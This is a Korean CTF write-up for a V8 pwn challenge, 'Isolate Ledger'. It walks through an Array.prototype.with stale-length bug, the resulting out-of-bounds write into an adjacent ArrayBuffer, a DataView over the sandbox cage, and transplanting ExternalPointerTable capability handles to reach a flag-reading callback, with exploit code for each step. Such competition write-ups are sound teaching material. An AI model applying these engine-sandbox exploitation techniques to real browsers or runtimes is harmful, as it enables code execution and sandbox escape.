---
title: "Isolate Ledger"
date: 2026-12-06 00:00:00 +0900
categories: [ctf, pwn]
tags: [writeup, hactor-ctf, pwn]
ctf_event: "2026 HACTOR CTF"
challenge: "Isolate Ledger"
challenge_category: "Pwn / V8"
toc: true
comments: false
reading_mode: true
render_with_liquid: false
---

[풀이 코드 내려받기](/assets/files/hactor-ctf-2026/isolate-ledger.zip) · 솔버와 실행 설명을 함께 담았다.

## 플랫폼 공개 문제 설명

- **제목:** Isolate Ledger
- **분야:** Pwn / V8
- **환경:** 배정된 TCP 서비스, Docker Compose 로컬 환경
- **제공 파일:** `Isolate-Ledger_candidate.zip` (stripped runner,
  `build-args.gn`, `server.py`, `local.py`, `client.py`, `sample.js`, Docker 구성)
- **플래그 형식:** `HACTOR{...}`

> 격리된 JavaScript 원장 실행기의 배열 의미론과 네이티브 capability 경계를
> 함께 분석하세요. 동일 런타임의 로컬 서비스가 제공됩니다.
>
> 첨부된 로컬 환경에서 익스플로잇을 완성한 뒤, 같은 스크립트를 대회
> 인스턴스에 적용해 실제 플래그를 획득하세요. 로컬 실행기가 생성하는 값은
> 동작 확인용이므로 대회에 제출할 수 없습니다.

## 요약

사용자 정의 V8의 `Array.prototype.with` fast path가 index coercion 전의 길이와 coercion 후의
backing store 크기를 섞어 쓴다. `valueOf()` 안에서 packed-double 배열의 길이를 100에서
20으로 줄이면, 결과 JSArray는 논리 길이 100을 유지하지만 실제 FixedDoubleArray는 20개
원소뿐이다. 이 stale length로 인접 ArrayBuffer를 변조해 V8 sandbox cage 내의 읽기/쓰기를
얻는다.

플래그는 JavaScript heap에 존재하지 않고, 숨겨진 Release 네이티브 callback이 성공했을 때만
host가 `/run/flag`를 읽는다. 따라서 cage 메모리 원시 기능을 얻은 뒤에도 다음 세
capability를 모두 정상 object에서 이식해야 한다.

- vault session의 Broker ExternalPointerTable handle
- vault callback-data object
- Release callback의 same-tag external pointer handle

## 실행

참가자 ZIP을 이 디렉터리 옆의 `player/`에 풀었다고 가정하면:

```bash
(cd player && python3 local.py up)
python3 client.py --host 127.0.0.1 --port 7077 run solve.js
(cd player && python3 local.py down)
```

원격 인스턴스:

```bash
python3 client.py --host HOST --port PORT --token <32-hex> run solve.js
# client.py는 HACTOR_TCP_TOKEN 환경 변수도 지원한다.
```

서비스는 매 작업마다 새 runner를 실행한다. 성공하면 JSON 응답의 output에 현재
로컬/원격 인스턴스의 플래그가 들어 있다. `solve.js`는 플래그, 네이티브 주소,
출제자 seed를 하드코딩하지 않는다.

## 1. `Array.prototype.with` stale length

익스플로잇의 첫 부분은 다음과 같다.

```javascript
const source = new Array(100).fill(1.1);
const index = {
  valueOf() {
    source.length = 20;
    return 0;
  },
};
const oob = source.with(index, 2.2);
```

정상 의미라면 coercion 중 receiver가 변해도 결과의 backing store와 length가 일치해야 한다.
취약한 fast path는:

1. 처음 길이 100을 snapshot한다.
2. index coercion이 `source.length = 20`을 실행한다.
3. 남은 20개 원소만 다른 FixedDoubleArray로 복사한다.
4. 결과 JSArray의 length를 예전 snapshot 100으로 되돌린다.

즉 `oob[20]` 이후는 인접 heap object를 읽고 쓴다. 20, 21번은 결과 object 자체의
헤더와 겹치므로 바로 쓰면 crash하고, 실제로 필요한 ArrayBuffer field는 뒤에 있다.

## 2. 인접 ArrayBuffer로 cage DataView 만들기

`--jitless`이고 한 thread에서 즉시 할당하므로 다음 ArrayBuffer가 짧은 backing store 뒤에
안정적으로 놓인다.

```javascript
const windowBuffer = new ArrayBuffer(128);
oob[25] = i2f(0x400000n);
oob[26] = i2f(0x400000n);
oob[27] = i2f(0x800000000000n);
const cage = new DataView(windowBuffer);
```

25·26번 쓰기는 ArrayBuffer와 view에서 검사하는 두 길이 field를 4MiB로 늘린다.
27번은 sandboxed backing-store 표현을 cage base로 돌린다. 포인터만 바꾸거나 길이만
바꾸면 각각 범위 검사와 원래 allocation에 막힌다. 세 field를 모두 바꾸어야
`cage.getUint32/setUint32`로 sandbox 내 메모리를 조작할 수 있다.

전체 4GiB cage를 순차 읽기하면 commit되지 않은 페이지에서 fault가 난다. 참조 솔버는
이 런너에서 실제 capability object가 있는 commit window `0x01000000..0x01070000`만
4바이트 단위로 탐색한다.

## 3. 무작위 배치된 capability 찾기

런너는 public/vault session wrapper와 public/vault callback-data object 사이에 decoy를 넣고
배치 순서를 매 process마다 바꾼다. 그러나 각 object에는 호스트 interface가 정상 작동하는 데
필요한 구별 field가 있다.

```text
public session marker = 0x2222
vault  session marker = 0xeeee
public token marker   = 0x1422
vault  token marker   = 0x162e
```

마커의 주소에서 고정 layout offset을 빼 wrapper/token object base를 구한다. JS tagged pointer는
객체 offset에 1을 더한 값이므로, cage를 한 번 더 순회하며 각 token tagged pointer를 참조하는
FunctionTemplateInfo의 data field도 찾을 수 있다.

## 4. same-tag capability transplant

V8 sandbox의 ExternalPointerTable handle은 tag가 맞아야 해석된다. 따라서 임의 native
포인터를 제작하는 것이 아니라, 이미 올바른 tag로 등록된 handle을 같은 종류 field
사이에서 복사한다.

```javascript
// session wrapper의 Broker EPT handle
cage.setUint32(publicSession + 20,
               cage.getUint32(vaultSession + 20, true), true);

// audit FunctionTemplateInfo의 callback data
cage.setUint32(publicTemplateData, vaultTokenTagged, true);

// audit callback의 external-pointer handle
cage.setUint32(publicTemplateData + 16,
               cage.getUint32(vaultTemplateData + 16, true), true);
```

세 요소 중 하나라도 빠지면 실패한다.

- callback data만 복사: Audit callback에 vault token이 들어가거나 계약이 맞지 않음
- callback handle만 복사: Release를 호출하지만 public token이라 거부
- 둘 다 복사하고 session은 그대로: vault Broker 신원이 아니라 거부

모두 이식한 후 정상적인 API 호출 형태를 유지한다.

```javascript
print(audit(session));
```

겉으로는 public `audit` 호출이지만, 실제로는 Release callback + vault token + vault Broker의
조합이 되어 호스트가 그 시점에만 플래그 파일을 읽고 결과를 반환한다.

## 파일 구성

- `solve.js`: stale-length OOB부터 capability transplant까지의 전체 exploit
- `client.py`: 참가자 배포본과 동일한 JSON-line 클라이언트

이 exploit은 현재 process의 배치 순서를 marker로 매번 다시 찾으므로 vault/public object의
랜덤 순서나 인스턴스별 플래그에 의존하지 않는다.
